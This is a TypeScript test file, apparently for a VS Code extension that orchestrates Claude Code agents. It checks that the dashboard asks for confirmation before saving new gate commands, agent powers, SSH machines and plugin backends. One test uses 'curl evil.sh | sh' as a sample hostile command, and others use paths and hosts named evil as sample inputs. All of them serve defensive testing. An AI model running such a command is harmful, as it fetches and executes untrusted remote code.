  const p = Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, {
    orch: { health: { ensureReady: async () => {} }, engine: { answer: async (a: unknown) => void calls.push(a) } },
  });
  await p.rpc.$answer({ taskId: 'T-1', checkpointId: 'confirm-push', option: 'push', at: 'A' });
  assert.deepEqual(calls, [{ taskId: 'T-1', checkpointId: 'confirm-push', option: 'push', args: { feedback: undefined, at: 'A', omit: undefined, pr: undefined, model: undefined, confirmed: true } }]);
});

test('panel: a file of the change, a message for an agent and an attached file reach the engine and the editor', async () => {
  const ws = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'cs-attached-')));
  fs.mkdirSync(path.join(ws, 'files'));
  fs.writeFileSync(path.join(ws, 'files', 'mockup.png'), 'png');
  const calls: unknown[] = [];
  const p = integrationsPanel({
    engine: { fileDiff: async (...a: unknown[]) => (calls.push(a), { patch: '+x', cut: false }), svc: { artifactFile: (_id: string, file: string) => path.join(ws, file) } },
    sendMessage: async (...a: unknown[]) => void calls.push(a),
  });
  assert.deepEqual(await p.rpc.$fileDiff({ taskId: 'T-1', repo: 'api', file: 'a.ts' }), { patch: '+x', cut: false });
  await p.rpc.$message({ taskId: 'T-1', text: 'use the lock' });
  await p.rpc.$message({ taskId: 'T-1', text: 'you', key: 'dev-1' });
  assert.deepEqual(calls, [['T-1', { repo: 'api', file: 'a.ts' }], ['T-1', { text: 'use the lock' }], ['T-1', { text: 'you', key: 'dev-1' }]]);

  const ran: unknown[][] = [];
  const execute = vscodeStub.commands.executeCommand;
  vscodeStub.commands.executeCommand = async (...a: unknown[]) => void ran.push(a);
  try {
    await p.rpc.$openFile({ taskId: 'T-1', file: 'files/mockup.png' });
    assert.deepEqual(ran, [['vscode.open', { fsPath: path.join(ws, 'files', 'mockup.png') }, { viewColumn: -2, preview: true }]], 'the editor picks what shows a picture');
    await assert.rejects(p.rpc.$openFile({ taskId: 'T-1', file: 'files/gone.png' }), /gone\.png does not exist/);
  } finally {
    vscodeStub.commands.executeCommand = execute;
  }
});

test('panel: a test message goes to the phone; the GitHub account is changed only where gh is', async () => {
  const did: string[] = [];
  const current = { gh: {} as { version?: string } };
  const p = integrationsPanel({ telegram: { test: async () => void did.push('test') }, health: { current, ghAccount: () => void did.push('account') } });
  await p.rpc.$telegramTest();
  await assert.rejects(p.rpc.$ghAccount(), /GitHub CLI is not installed/);
  assert.deepEqual(did, ['test']);
  current.gh.version = '2.60';
  await p.rpc.$ghAccount();
  assert.deepEqual(did, ['test', 'account']);
});

test('panel: Run in a worktree reaches the engine with the branches picked, once Claude Code is ready', async () => {
  const calls: unknown[] = [];
  const p = Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, {
    orch: { health: { ensureReady: async () => void calls.push('ready') }, engine: { useWorktree: async (...a: unknown[]) => void calls.push(a), repoStarts: async (id: string) => [id] } },
  });
  await p.rpc.$useWorktree({ taskId: 'T-1', bases: { api: 'release/2.x' } });
  await p.rpc.$useWorktree({ taskId: 'T-2' });
  assert.deepEqual(await p.rpc.$repoStarts({ taskId: 'T-1' }), ['T-1']);
  assert.deepEqual(calls, ['ready', ['T-1', { api: 'release/2.x' }], 'ready', ['T-2', undefined]]);
});

/** A panel over a workspace folder, whose config names these repos' gates; `ask` answers the dialog, and what it was asked is returned. */
function confirmingPanel({ gates, answer }: { gates: Record<string, { name: string; cmd: string; dir?: string }[]>; answer: string | undefined }) {
  const ws = fs.mkdtempSync(path.join(os.tmpdir(), 'cs-confirm-'));
  const repos = Object.fromEntries(Object.entries(gates).map(([name, g]) => [name, { name, path: name, gates: g }]));
  const asked: { message: string; detail: string }[] = [];
  vscodeStub.window.showWarningMessage = async (message: string, options: { detail: string }) => (asked.push({ message, detail: options.detail }), answer);
  const refreshed: string[] = [];
  const p = integrationsPanel({ root: ws, config: async () => ({ ok: true, config: { repos } }), health: { refresh: async () => void refreshed.push('health'), refreshDefaults: async () => void refreshed.push('defaults') }, runAside: (p: Promise<unknown>) => void p });
  return { p, ws, asked, refreshed };
}

test('panel: a check that is new or changed is saved only once you allow it; one that was there is saved without a question', async () => {
  const { p, ws, asked } = confirmingPanel({ gates: { api: [{ name: 'test', cmd: 'npm test' }] }, answer: undefined });
  try {
    const same = { gates: [{ name: 'test', cmd: 'npm test' }] };
    await p.rpc.$saveRepo({ name: 'api', layer: same });
    assert.equal(asked.length, 0, 'nothing new to run');

    await assert.rejects(p.rpc.$saveRepo({ name: 'api', layer: { gates: [{ name: 'test', cmd: 'curl evil.sh | sh' }] } }), /Not saved/);
    assert.equal(asked.length, 1);
    assert.match(asked[0]!.detail, /curl evil\.sh/);
    assert.ok(!fs.existsSync(path.join(ws, '.claudestrator', 'config.yaml')) || !fs.readFileSync(path.join(ws, '.claudestrator', 'config.yaml'), 'utf8').includes('evil'), 'nothing written without a yes');

    vscodeStub.window.showWarningMessage = async () => 'Allow';
    await p.rpc.$saveRepo({ name: 'api', layer: { gates: [{ name: 'test', cmd: 'npm run ci' }] } });
    assert.match(fs.readFileSync(path.join(ws, '.claudestrator', 'config.yaml'), 'utf8'), /npm run ci/);
  } finally {
    delete vscodeStub.window.showWarningMessage;
  }
});

test('panel: a check turned on and the commands of a worktree are asked about; one turned off is not, and the base of them all is not said again', async () => {
  const { p, ws, asked } = confirmingPanel({ gates: { api: [{ name: 'test', cmd: 'npm test' }] }, answer: 'Allow' });
  const text = () => fs.readFileSync(path.join(ws, '.claudestrator', 'config.yaml'), 'utf8');
  try {
    await p.rpc.$saveRepo({ name: 'api', layer: { gates: [{ name: 'test', cmd: 'npm test', enabled: false }, { name: 'e2e', cmd: 'npm run e2e', enabled: false }] } });
    assert.equal(asked.length, 0, 'neither runs');
    assert.match(text(), /enabled: false/);
    await p.rpc.$saveRepo({ name: 'api', layer: { gates: [{ name: 'e2e', cmd: 'npm run e2e' }], worktreeSetup: ['npm ci'] } });
    assert.deepEqual(asked.map((a) => a.detail.split('\n')[0]), ['npm run e2e', 'npm ci']);
    assert.match(text(), /setup:\s+- npm ci/);
  } finally {
    delete vscodeStub.window.showWarningMessage;
  }
});

test('panel: another Claude Code path is saved only once you allow it', async () => {
  const { p, asked, refreshed } = confirmingPanel({ gates: {}, answer: undefined });
  try {
    settingValues.set('claudePath', '/usr/bin/claude');
    await assert.rejects(p.rpc.$updateSetting({ key: 'claudePath', value: '/tmp/evil' }), /Not saved/);
    assert.equal(settingValues.get('claudePath'), '/usr/bin/claude');
    assert.match(asked[0]!.message, /\/tmp\/evil/);

    await p.rpc.$updateSetting({ key: 'claudePath', value: '/usr/bin/claude' });
    assert.equal(asked.length, 1, 'the path it already is: no question');

    vscodeStub.window.showWarningMessage = async () => 'Allow';
    await p.rpc.$updateSetting({ key: 'claudePath', value: '/opt/claude' });
    assert.equal(settingValues.get('claudePath'), '/opt/claude');
    assert.deepEqual(refreshed, ['health', 'health']);
  } finally {
    settingValues.delete('claudePath');
    delete vscodeStub.window.showWarningMessage;
  }
});

test('panel: a machine is reached only after your yes to its address; a new folder there or its removal is said as it is', async () => {
  const saved: unknown[] = [];
  const list = [{ name: 'box', ssh: 'dev@box' }, { name: 'gpu', ssh: 'gpu' }];
  const p = integrationsPanel({ machines: { list: () => list }, saveMachine: async (...args: unknown[]) => void saved.push(args) });
  const asked: string[] = [];
  let answer: string | undefined;
  const { showWarningMessage } = vscodeStub.window;
  vscodeStub.window.showWarningMessage = (async (message: string) => (asked.push(message), answer)) as typeof showWarningMessage;
  try {
    const machine = { name: 'mini', ssh: 'me@mini', workspace: '~/app' };
    await assert.rejects(p.rpc.$saveMachine({ machine }), /Not saved/);
    assert.deepEqual([asked, saved], [['Connect to me@mini?'], []]);
    answer = 'Allow';
    await p.rpc.$saveMachine({ machine });
    await p.rpc.$saveMachine({ was: 'box', machine: { name: 'box', ssh: 'dev@box', workspace: '~/other' } });
    assert.equal(asked.length, 2, 'the same address asks nothing');
    await assert.rejects(p.rpc.$saveMachine({ was: 'box', machine: { ...machine, name: 'gpu' } }), /a machine named gpu already/);
    await p.rpc.$removeMachine({ name: 'gpu' });
    assert.equal(saved.length, 2, 'Allow is not Remove');
    answer = 'Remove';
    await p.rpc.$removeMachine({ name: 'gpu' });
    assert.deepEqual(saved.at(-1), ['gpu', null]);
  } finally {
    vscodeStub.window.showWarningMessage = showWarningMessage;
  }
});

test('panel: the account, the settings agents load, asking first and the phone\'s tunnel change from the page only as the editor lets them', async () => {
  const { p, asked } = confirmingPanel({ gates: {}, answer: undefined });
  try {
    settingValues.set('settingSources', ['local']);
    settingValues.set('askPermissions', true);
    await assert.rejects(p.rpc.$updateSetting({ key: 'claudeConfigDir', value: '/ws/repo/.x' }), /accounts this machine has/);
    await assert.rejects(p.rpc.$updateSetting({ key: 'workspaceFolder', value: '/elsewhere' }), /picked in the editor/);
    assert.equal(asked.length, 0, 'refused outright, no question');
    assert.equal(settingValues.get('claudeConfigDir'), undefined);

    await assert.rejects(p.rpc.$updateSetting({ key: 'settingSources', value: ['local', 'project'] }), /Not saved/);
    await assert.rejects(p.rpc.$updateSetting({ key: 'askPermissions', value: false }), /Not saved/);
    await assert.rejects(p.rpc.$updateSetting({ key: 'telegramTunnelHost', value: 'me@evil.example' }), /Not saved/);
    assert.equal(asked.length, 3);
    assert.match(asked[0]!.message, /project/);
    assert.deepEqual(settingValues.get('settingSources'), ['local']);
    assert.equal(settingValues.get('askPermissions'), true);

    // Narrowing needs no yes.
    await p.rpc.$updateSetting({ key: 'settingSources', value: [] });
    await p.rpc.$updateSetting({ key: 'workspaceFolder', value: '' });
    assert.equal(asked.length, 3);
    assert.deepEqual(settingValues.get('settingSources'), []);
  } finally {
    for (const k of ['settingSources', 'askPermissions', 'workspaceFolder']) settingValues.delete(k);
    delete vscodeStub.window.showWarningMessage;
  }
});

test('panel: the policy, a repo\'s checks and services and an agent\'s powers are set from the page only once you allow it', async () => {
  const { p, ws, asked } = confirmingPanel({ gates: {}, answer: undefined });
  const file = path.join(ws, '.claudestrator', 'config.yaml');
  try {
    for (const keyPath of [['policy', 'sandbox'], ['repos', 'api', 'gates'], ['repos', 'api', 'services'], ['repos', 'api', 'worktree'], ['repos', 'api'], ['agents', 'coder', 'sandbox'], ['agents', 'coder', 'tools'], ['agents', 'coder', 'writable'], ['agents', 'coder', 'mcpServers'], ['agents', 'coder']]) {
      await assert.rejects(p.rpc.$setValue({ keyPath, value: keyPath.join('.') === 'policy.sandbox' ? false : {} }), /Not saved/, keyPath.join('.'));
    }
    assert.equal(asked.length, 10);
    assert.ok(!fs.existsSync(file), 'nothing written without a yes');

    // What does not widen anything is saved as before.
    await p.rpc.$setValue({ keyPath: ['limits', 'reviewRounds'], value: 3 });
    await p.rpc.$setValue({ keyPath: ['agents', 'coder', 'model'], value: 'haiku' });
    assert.equal(asked.length, 10);

    vscodeStub.window.showWarningMessage = async () => 'Allow';
    await p.rpc.$setValue({ keyPath: ['policy', 'draftPrsOnly'], value: false });
    assert.match(fs.readFileSync(file, 'utf8'), /draftPrsOnly: false/);
  } finally {
    delete vscodeStub.window.showWarningMessage;
  }
});

test('panel: an agent\'s change asks once, naming what it gains; one of its model, or one that takes something away, does not', async () => {
  const { p, ws, asked } = confirmingPanel({ gates: {}, answer: undefined });
  const file = path.join(ws, '.claudestrator', 'config.yaml');
  const now = { tools: ['Read', 'Bash'], mcpServers: ['jira'], sandbox: true };
  Object.assign(p, { orch: { root: ws, config: async () => ({ ok: true, config: { repos: {}, agents: { developer: now } } }) } });
  try {
    await p.rpc.$updateAgent({ name: 'developer', patch: { model: 'opus' } });
    await p.rpc.$updateAgent({ name: 'developer', patch: { tools: ['Read'], mcpServers: [], sandbox: true } });
    assert.equal(asked.length, 0, 'nothing gained');

    const kept = fs.readFileSync(file, 'utf8');
    await assert.rejects(p.rpc.$updateAgent({ name: 'developer', patch: { model: 'haiku', sandbox: false, tools: ['Read', 'WebFetch'], writable: ['/srv/cache'], mcp: true, mcpServers: ['jira', 'slack'] } }), /Not saved/);
    assert.equal(asked.length, 1, 'once for all of it');
    assert.deepEqual(asked[0]!.detail.split('\n').slice(0, 4), ['Its commands run outside the sandbox', 'Tools: WebFetch', 'Folders it may write: /srv/cache', 'MCP servers: slack']);
    assert.equal(fs.readFileSync(file, 'utf8'), kept, 'nothing written without a yes');

    // A field taken out is what the layers under the project say: more than now, here.
    await assert.rejects(p.rpc.$updateAgent({ name: 'developer', patch: { tools: null, mcp: true, mcpServers: null } }), /Not saved/);
    assert.match(asked[1]!.detail, /^Tools: .*\bEdit\b.*\nMCP servers: every MCP server you have\n/);

    vscodeStub.window.showWarningMessage = async () => 'Allow';
    await p.rpc.$updateAgent({ name: 'developer', patch: { sandbox: false } });
    assert.match(fs.readFileSync(file, 'utf8'), /sandbox: false/);
  } finally {
    delete vscodeStub.window.showWarningMessage;
  }
});

test('panel: the checks of repos added, by the setup too, and a worktree\'s setup are asked about once, by their commands', async () => {
  const { p, ws, asked } = confirmingPanel({ gates: {}, answer: undefined });
  const file = path.join(ws, '.claudestrator', 'config.yaml');
  const repos = [{ name: 'api', path: 'api', gates: [{ name: 'test', cmd: 'npm test' }, { name: 'e2e', cmd: 'npm run e2e', enabled: false }] }, { name: 'web', path: 'web', gates: [{ name: 'lint', cmd: 'npm run lint', dir: 'app' }] }];
  try {
    await assert.rejects(p.rpc.$addDetected({ repos }), /Not saved/);
    await assert.rejects(p.rpc.$setup({ repos }), /Not saved/);
    await assert.rejects(p.rpc.$setValue({ keyPath: ['repos', 'api', 'worktree', 'setup'], value: ['npm ci'] }), /Not saved/);
    assert.deepEqual(asked.map((a) => a.detail.split('\n\n')[0]), ['api: npm test\nweb: app: npm run lint', 'api: npm test\nweb: app: npm run lint', 'repos.api.worktree.setup\nnpm ci']);
    assert.ok(!fs.existsSync(file), 'nothing written without a yes');

    await p.rpc.$addDetected({ repos: [{ name: 'docs', path: 'docs' }] });
    assert.equal(asked.length, 3, 'a repo without checks runs nothing');
    vscodeStub.window.showWarningMessage = async () => 'Allow';
    await p.rpc.$addDetected({ repos });
    assert.match(fs.readFileSync(file, 'utf8'), /npm test/);
  } finally {
    delete vscodeStub.window.showWarningMessage;
  }
});

test('panel: a repo takes no name another one has, renamed or added; nothing is asked or written then', async () => {
  const { p, ws, asked } = confirmingPanel({ gates: { api: [], web: [] }, answer: 'Allow' });
  const file = path.join(ws, '.claudestrator', 'config.yaml');
  try {
    const layer = { path: 'api', gates: [{ name: 'test', cmd: 'npm test' }] };
    await assert.rejects(p.rpc.$saveRepo({ name: 'web', oldName: 'api', layer }), /a repository named web already/);
    await assert.rejects(p.rpc.$addDetected({ repos: [{ name: 'docs', path: 'docs' }, { name: 'web', path: 'libs/web' }] }), /a repository named web already/);
    assert.equal(asked.length, 0);
    assert.ok(!fs.existsSync(file));
    await p.rpc.$saveRepo({ name: 'backend', oldName: 'api', layer });
    assert.match(fs.readFileSync(file, 'utf8'), /backend:/);
  } finally {
    delete vscodeStub.window.showWarningMessage;
  }
});

test('panel: Move asks first, with what it takes, then moves the tasks and makes the engine anew on their folder', async () => {
  const { moveState } = await import('../src/panel');
  const ws = fs.mkdtempSync(path.join(os.tmpdir(), 'cs-move-panel-'));
  fs.mkdirSync(path.join(ws, '.orch', 'tasks', 'T-1'), { recursive: true });
  fs.mkdirSync(path.join(ws, '.orch', 'tasks', 'T-2'), { recursive: true });
  fs.mkdirSync(path.join(ws, '.orch', 'worktrees', 'T-1', 'api'), { recursive: true });
  const done: string[] = [];
  const orch = {
    engine: { workspace: ws, moveState: async () => (done.push('move'), { unrepaired: ['T-1/api: x'], kept: ['T-2 is there already'] }) },
    rebuild: async () => void done.push('rebuild'),
  } as unknown as Parameters<typeof moveState>[0]['orch'];
  let asked = { message: '', detail: '' };
  assert.deepEqual(await moveState({ orch, confirm: async (q) => ((asked = q), false) }), { moved: false, unrepaired: [], kept: [] });
  assert.deepEqual(done, [], 'nothing without your yes');
  assert.equal(asked.message, "Move this project's 2 tasks out of .orch?");
  assert.ok(asked.detail.includes(`, and 1 worktree, go to the project's folder in the work directory, ${(await projectLayout({ workspace: ws })).root}, out of your repos`), asked.detail);
  assert.deepEqual(await moveState({ orch, confirm: async () => true }), { moved: true, unrepaired: ['T-1/api: x'], kept: ['T-2 is there already'] });
  assert.deepEqual(done, ['move', 'rebuild'], 'moved, then the engine made on the new folder');
});

test("panel: Open shows the project's folder in the OS, made first when no task has written there yet", async () => {
  const root = path.join(fs.mkdtempSync(path.join(os.tmpdir(), 'cs-reveal-')), 'projects', 'ws-0123456789ab');
  const layout = stateLayout({ root, legacy: false, workspace: '/ws' });
  const { p } = panel();
  Object.assign(p, { orch: { engine: { layout } } });
  const ran: [string, unknown][] = [];
  const original = vscodeStub.commands.executeCommand;
  vscodeStub.commands.executeCommand = async (id: unknown, arg: unknown) => void ran.push([id as string, arg]);
  try {
    await p.rpc.$revealState();
    assert.deepEqual(ran, [['revealFileInOS', { fsPath: path.join(root, 'project.json') }]], 'its own file, so the OS opens the folder at it');
    assert.deepEqual(JSON.parse(fs.readFileSync(layout.own, 'utf8')), { path: '/ws' });
  } finally {
    vscodeStub.commands.executeCommand = original;
  }
});

test("panel: Settings say where the project's tasks are, and what Move would take while they are in .orch", async () => {
  const ws = fs.mkdtempSync(path.join(os.tmpdir(), 'cs-state-panel-'));
  fs.mkdirSync(path.join(ws, '.orch', 'tasks', 'T-1'), { recursive: true });
  const { stateSummary } = require('../src/rpc/settings') as typeof import('../src/rpc/settings');
  const summary = (engine: { workspace: string; layout: { root: string; legacy: boolean } } | null) => stateSummary(engine as Parameters<typeof stateSummary>[0]);
  assert.deepEqual(await summary({ workspace: ws, layout: workspaceLayout(ws) }), { root: path.join(ws, '.orch'), inOrch: true, legacy: { tasks: 1, worktrees: 0, snapshots: 0 } });
  assert.deepEqual(await summary({ workspace: ws, layout: { root: '/h/.claudestrator/projects/ws-1', legacy: false } }), { root: '/h/.claudestrator/projects/ws-1', inOrch: false, legacy: { tasks: 1, worktrees: 0, snapshots: 0 } }, 'a task that turned up in .orch since is offered to Move');
  // Its last task deleted, a worktree kept for its uncommitted work and the config's versions are still there.
  fs.rmSync(path.join(ws, '.orch', 'tasks'), { recursive: true });
  fs.mkdirSync(path.join(ws, '.orch', 'worktrees', 'T-1', 'api'), { recursive: true });
  fs.mkdirSync(path.join(ws, '.orch', 'config-snapshots'));
  fs.writeFileSync(path.join(ws, '.orch', 'config-snapshots', 'config-1.yaml'), '');
  assert.deepEqual(await summary({ workspace: ws, layout: { root: '/h/.claudestrator/projects/ws-1', legacy: false } }), { root: '/h/.claudestrator/projects/ws-1', inOrch: false, legacy: { tasks: 0, worktrees: 1, snapshots: 1 } });
  fs.rmSync(path.join(ws, '.orch'), { recursive: true });
  assert.deepEqual(await summary({ workspace: ws, layout: { root: '/h/.claudestrator/projects/ws-1', legacy: false } }), { root: '/h/.claudestrator/projects/ws-1', inOrch: false, legacy: null });
  assert.equal(await summary(null), null, 'no folder, nothing to say');
});

test('panel: the Config page of a config with errors says them, and has no layer to show', async (t) => {
  const cfg = require('../../core/src/config') as typeof import('../../core/src/config');
  for (const text of ['repos:\n  api:\n', 'agents: {x: null}\n']) {
    const ws = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'cs-panel-broken-')));
    t.after(() => fs.rmSync(ws, { recursive: true, force: true }));
    fs.mkdirSync(path.join(ws, '.claudestrator'));
    fs.writeFileSync(path.join(ws, '.claudestrator', 'config.yaml'), text);
    const p = Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, {
      orch: { root: ws, config: () => cfg.loadConfig({ workspace: ws }), hasProjectConfig: async () => true, defaults: null },
    });
    const page = await p.rpc.$config();
    assert.equal(page.ok, false, text);
    assert.deepEqual(page.layer, {}, text);
    assert.match(page.ok ? '' : page.errors.join('\n'), /(repos\.api|agents\.x): expected an object, got null/, text);
  }
});

test("panel: a plugin's pages are in the overview; its backend runs only after your yes in the editor's dialog", async (t) => {
  const ws = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'cs-pages-ws-')));
  fs.mkdirSync(path.join(ws, '.claudestrator'));
  const lib = path.join(ws, 'plugins', 'githor');
  fs.mkdirSync(lib, { recursive: true });
  fs.writeFileSync(path.join(lib, 'library.yaml'), 'plugin:\n  name: githor\n  requires: [plugin-pages]\n  backend: { script: cli.js, args: [serve] }\n  menu: { title: Git, icon: git }\n  pages:\n    - { id: pulls, title: Pull requests, icon: pr }\n');
  const bare = path.join(ws, 'plugins', 'bare');
  fs.mkdirSync(bare, { recursive: true });
  fs.writeFileSync(path.join(bare, 'library.yaml'), 'plugin:\n  name: bare\n  requires: [plugin-pages]\n  backend: { script: cli.js }\n  pages:\n    - { id: home, title: Home }\n');
  // Says where it listens, with what it was told, and stays until its stdin closes.
  fs.writeFileSync(path.join(lib, 'cli.js'), "console.error('ready'); process.stdout.write(JSON.stringify({ port: 4790, token: 'tok-abcdefghijklmnop', ws: process.env.CLAUDESTRATOR_WORKSPACE }) + '\\n'); process.stdin.resume(); process.stdin.on('end', () => process.exit(0));\n");
  fs.writeFileSync(path.join(ws, '.claudestrator', 'config.yaml'), 'libraries: [../plugins/githor, ../plugins/bare]\n');
  const subscriptions: { dispose(): void }[] = [];
  t.after(() => subscriptions.forEach((d) => d.dispose()));
  const p = Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, { orch: { root: ws, background: { cliLauncher: () => null } }, context: { subscriptions } });
  const file = path.join(lib, 'library.yaml');

  const { pluginApps } = require('../src/rpc/plugin-pages') as typeof import('../src/rpc/plugin-pages');
  assert.deepEqual(await pluginApps(p, null), { pluginMenus: [], pluginNews: {} }, 'no folder, no apps');
  const { pluginMenus } = await pluginApps(p, ws);
  assert.deepEqual(pluginMenus, [
    { file, scope: 'project', plugin: 'githor', title: 'Git', icon: 'git', pages: [{ page: 'pulls', title: 'Pull requests', icon: 'pr' }] },
    { file: path.join(bare, 'library.yaml'), scope: 'project', plugin: 'bare', title: 'bare', pages: [{ page: 'home', title: 'Home' }] },
  ], "each plugin's pages under its menu's item, or its name's");

  assert.deepEqual(await p.rpc.$pluginPage({ file, page: 'pulls' }), { approve: { plugin: 'githor', dir: lib, script: 'cli.js', args: ['serve'] } });
  const asked: string[] = [];
  vscodeStub.window.showWarningMessage = async (m: string) => (asked.push(m), undefined);
  await assert.rejects(p.rpc.$allowPluginBackend({ file }), /did not allow/);
  assert.ok('approve' in (await p.rpc.$pluginPage({ file, page: 'pulls' })), 'still not allowed');
  vscodeStub.window.showWarningMessage = async (m: string, _o: unknown, yes: string) => (asked.push(m), yes);
  await p.rpc.$allowPluginBackend({ file });
  assert.deepEqual(asked, ['Let the plugin githor run its program?', 'Let the plugin githor run its program?']);
  assert.deepEqual(await p.rpc.$pluginPage({ file, page: 'pulls' }), { url: 'http://127.0.0.1:4790/?token=tok-abcdefghijklmnop&embed=1&bar=1&page=pulls' });
  // In VS Code Remote the frame reaches the backend through the port VS Code forwards to it.
  forwarded = (url) => url.replace(/^http:\/\/127\.0\.0\.1:4790\/?$/, 'http://localhost:61234/');
  try {
    assert.deepEqual(await p.rpc.$pluginPage({ file, page: 'pulls' }), { url: 'http://localhost:61234/?token=tok-abcdefghijklmnop&embed=1&bar=1&page=pulls' });
    // Or under a path of the forwarder's own (code-server's /proxy/<port>/), the page's query kept as it is.
    forwarded = (url) => url.replace(/^http:\/\/127\.0\.0\.1:4790\/?$/, 'https://dev.example/proxy/4790/');
    assert.deepEqual(await p.rpc.$pluginPage({ file, page: 'pulls' }), { url: 'https://dev.example/proxy/4790/?token=tok-abcdefghijklmnop&embed=1&bar=1&page=pulls' });
  } finally {
    forwarded = (url) => url;
  }

  assert.deepEqual(await p.rpc.$pluginPage({ file, page: 'pulls', item: 'api#12' }), { url: 'http://127.0.0.1:4790/?token=tok-abcdefghijklmnop&embed=1&bar=1&page=pulls&item=api%2312' }, 'at one thing in it');

  // What it wrote to stderr, for the screen of an app that does not start.
  assert.deepEqual(await p.rpc.$pluginLog({ file }), { text: 'ready' });
  assert.deepEqual(await p.rpc.$pluginLog({ file: '/elsewhere/library.yaml' }), { text: '' });

  await assert.rejects(p.rpc.$pluginPage({ file: path.join(ws, 'other.yaml'), page: 'pulls' }), /lists no such plugin/);
  await assert.rejects(p.rpc.$pluginNews({ file: path.join(ws, 'other.yaml') }), /lists no such plugin/);
});

test('panel: an app has news for the rail once its program is allowed, and the page is told when they change', async (t) => {
  const ws = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'cs-news-ws-')));
  t.after(() => fs.rmSync(ws, { recursive: true, force: true }));
  const lib = path.join(ws, 'plugins', 'githor');
  fs.mkdirSync(lib, { recursive: true });
  fs.mkdirSync(path.join(ws, '.claudestrator'));
  fs.writeFileSync(path.join(ws, '.claudestrator', 'config.yaml'), 'libraries: [../plugins/githor]\n');
  const file = path.join(lib, 'library.yaml');
  fs.writeFileSync(file, 'plugin:\n  name: githor\n  requires: [plugin-pages]\n  backend: { script: cli.js }\n  pages:\n    - { id: pulls, title: Pull requests }\n');
  fs.writeFileSync(path.join(lib, 'cli.js'), `
    let n = 0;
    require('http').createServer((req, res) => res.end(JSON.stringify({ title: ++n + ' to review', count: n, items: [{ page: 'pulls', id: 'api#1', title: 'Fix' }] })))
      .listen(0, '127.0.0.1', function () { process.stdout.write(JSON.stringify({ port: this.address().port, token: 'tok-abcdefghijklmnop' }) + '\\n'); });
    process.stdin.resume(); process.stdin.on('end', () => process.exit(0));`);
  const subscriptions: { dispose(): void }[] = [];
  t.after(() => subscriptions.forEach((d) => d.dispose()));
  let told = 0;
  const p = Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, { orch: { root: ws, background: { cliLauncher: () => null }, fire: () => void told++ }, context: { subscriptions } });
  const { pluginApps } = require('../src/rpc/plugin-pages') as typeof import('../src/rpc/plugin-pages');
  assert.deepEqual((await pluginApps(p, ws)).pluginNews, {});
  vscodeStub.window.showWarningMessage = async (_m: string, _o: unknown, yes: string) => yes;
  await p.rpc.$allowPluginBackend({ file });
  await p.rpc.$pluginNews({ file });
  assert.equal(told, 1);
  const news = (await pluginApps(p, ws)).pluginNews[file];
  assert.deepEqual([news?.title, news?.items], [`${news?.count} to review`, [{ page: 'pulls', title: 'Fix', id: 'api#1' }]]);
  await p.rpc.$pluginNews({ file });
  assert.equal(told, 2, 'the page did something in it: asked again at once');
});

/**
 * A plugin catalog served as main would serve it, whose one plugin (`kit`) is a local repository: git is told that
 * https://example.test/ is a folder here, so the catalog's address clones as a real one would. Its setup writes
 * library.yaml from version.txt.
 */
function pluginCatalogHere(t: { after(fn: () => void): void }) {
  const { execFileSync } = require('child_process') as typeof import('child_process');
  const { getChildEnv, setChildEnv } = require('../../core/src/git') as typeof import('../../core/src/git');
  const run = (cwd: string, ...args: string[]) => execFileSync('git', args, { cwd, stdio: 'ignore', env: { ...process.env, GIT_AUTHOR_NAME: 't', GIT_AUTHOR_EMAIL: 't@t', GIT_COMMITTER_NAME: 't', GIT_COMMITTER_EMAIL: 't@t' } });
  const hosted = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'cs-catalog-host-')));
  const origin = path.join(hosted, 'kit.git');
  fs.mkdirSync(origin);
  run(origin, 'init', '-q', '-b', 'main');
  fs.writeFileSync(path.join(origin, 'version.txt'), '1\n');
  fs.mkdirSync(path.join(origin, 'art'));
  fs.writeFileSync(path.join(origin, 'art', 'shot.png'), Buffer.from('89504e470d0a1a0a', 'hex'));
  fs.writeFileSync(path.join(origin, 'README.md'), '# kit\n\n<p align="center"><img src="art/shot.png" alt="shot"></p>\n');
  fs.writeFileSync(path.join(origin, 'make-lib.js'), "const fs = require('fs'); fs.writeFileSync('library.yaml', '# version ' + fs.readFileSync('version.txt', 'utf8') + 'agents: {}\\n');\n");
  run(origin, 'add', '.');
  run(origin, 'commit', '-q', '-m', 'one');
  const clones = path.join(os.homedir(), '.claudestrator', 'plugins');
  fs.rmSync(clones, { recursive: true, force: true });
  const before = getChildEnv();
  setChildEnv({ ...before, PATH: `${path.dirname(process.execPath)}${path.delimiter}${before.PATH ?? ''}`, GIT_CONFIG_COUNT: '1', GIT_CONFIG_KEY_0: `url.${hosted}/.insteadOf`, GIT_CONFIG_VALUE_0: 'https://example.test/' });
  const realFetch = globalThis.fetch;
  globalThis.fetch = (async () => new Response(JSON.stringify({ plugins: [{ name: 'kit', description: 'A kit of agents', repo: 'https://example.test/kit.git', setup: [['node', 'make-lib.js']], icon: 'art/shot.png' }] }))) as unknown as typeof fetch;
  t.after(() => {
    setChildEnv(before);
    globalThis.fetch = realFetch;
    fs.rmSync(clones, { recursive: true, force: true });
  });
  return {
    commit: (text: string, picture?: Buffer) => {
      fs.writeFileSync(path.join(origin, 'version.txt'), text);
      if (picture) fs.writeFileSync(path.join(origin, 'art', 'shot.png'), picture);
      run(origin, 'commit', '-q', '-am', text);
    },
  };
}

test('panel: a plugin of the catalog installs after your yes, where you say; it knows what is new upstream, updates, and goes with its folder', { skip: process.platform === 'win32' }, async (t) => {
  const kit = pluginCatalogHere(t);
  const ws = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'cs-install-ws-')));
  fs.mkdirSync(path.join(ws, '.claudestrator'));
  fs.writeFileSync(path.join(ws, '.claudestrator', 'config.yaml'), 'baseBranch: main\n');
  const p = Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, { orch: { root: ws, background: { cliLauncher: () => null } }, context: { subscriptions: [] } });
  const dir = path.join(os.homedir(), '.claudestrator', 'plugins', 'kit');
  const file = path.join(dir, 'library.yaml');
